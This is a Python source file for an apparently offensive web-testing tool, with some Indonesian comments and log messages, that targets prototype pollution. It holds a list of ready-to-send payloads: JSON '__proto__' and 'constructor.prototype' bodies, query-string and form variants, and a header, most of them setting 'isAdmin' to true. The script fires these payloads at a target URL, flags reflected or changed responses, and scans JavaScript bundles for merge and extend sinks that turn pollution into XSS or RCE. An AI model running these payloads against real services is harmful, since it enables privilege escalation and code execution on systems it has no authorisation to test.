#!/usr/bin/env python3
"""offensive-prototype-pollution - server and client side prototype pollution.

Emits JSON, query-string and form payloads that hit unsafe merges, probes an
endpoint for pollution side effects, and scans client bundles for the sinks that
turn pollution into XSS or RCE (lodash merge, jQuery extend, object-path set).
"""
import argparse
import json
import os
import re
import sys
import urllib.parse

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

PAYLOADS = {
    "json-proto": '{"__proto__":{"isAdmin":true}}',
    "json-constructor": '{"constructor":{"prototype":{"isAdmin":true}}}',
    "json-nested": '{"a":{"__proto__":{"polluted":"mred"}}}',
    "query-bracket": "__proto__[isAdmin]=true",
    "query-dot": "__proto__.isAdmin=true",
    "form-proto": "__proto__[polluted]=mred",
    "header": "X-Forwarded-Host: __proto__.isAdmin=true",
}

SINKS = [
    (r"_\.merge\s*\(", "lodash merge"),
    (r"_\.defaultsDeep\s*\(", "lodash defaultsDeep"),
    (r"\$\.extend\s*\(\s*true", "jQuery deep extend"),
    (r"object-path|set-value|deep-set", "path setter library"),
    (r"JSON\.parse\s*\([^)]*\)\s*;?\s*_\.merge", "parse lalu merge"),
    (r"querystring\.parse|qs\.parse", "query parser (cek depth limit)"),
    (r"structuredClone|Object\.assign\s*\(", "shallow assign (biasanya aman)"),
]


def probe_json(url, payload, timeout, headers=None):
    return net.post(url, data=payload, timeout=timeout,
                    headers={"Content-Type": "application/json", **(headers or {})})


def run(a):
    log.banner("prototype pollution")
    if not a.url:
        for k, v in PAYLOADS.items():
            log.raw(f"    {k:<18} {v}")
        return 0

    base = probe_json(a.url, json.dumps({"x": 1}), a.timeout)
    log.info(f"baseline {base.status} {base.length}b")

    hits = []
    for name, payload in PAYLOADS.items():
        if name.startswith("query"):
            sep = "&" if "?" in a.url else "?"
            url = a.url + sep + payload
            r = net.get(url, timeout=a.timeout)
        elif name == "header":
            k, v = payload.split(": ", 1)
            r = net.get(a.url, headers={k: v}, timeout=a.timeout)
        elif name.startswith("form"):
            r = net.post(a.url, data=payload, timeout=a.timeout)
        else:
            r = probe_json(a.url, payload, a.timeout)

        if not r.status:
            continue
        reflected = "mred" in r.text or "isAdmin" in r.text
        changed = abs(r.length - base.length) > 24 or r.status != base.status
        if reflected or changed:
            log.ok(f"{name:<18} {r.status} {r.length}b "
                   f"{'REFLECTED' if reflected else 'BEHAVIOUR CHANGED'}")
            hits.append((name, r.status, r.length, reflected))
            if reflected:
                log.raw("    " + r.text[:220].replace("\n", " "))
        else:
            log.info(f"{name:<18} tidak terlihat")

    if a.js:
        log.info("scan sink di bundle")
        for u in a.js.split(","):
            r = net.get(u.strip(), timeout=a.timeout)
            for pat, why in SINKS:
                for m in re.finditer(pat, r.text):
                    log.ok(f"{why}: {r.text[max(0, m.start() - 40):m.end() + 60][:140]}")
                    break

    if not hits:
        log.warn("nol indikator; coba klien-side: __proto__ lewat URL fragment + gadget DOM")
    if a.evidence and hits:
        log.save(a.evidence, "prototype.txt",
                 "\n".join("\t".join(map(str, h)) for h in hits))
    return 0


def add_args(p):
    p.add_argument("--url", default="")
    p.add_argument("--js", default="", help="bundle JS, pisah koma")
    p.add_argument("--timeout", type=float, default=12)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_prototype_pollution", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
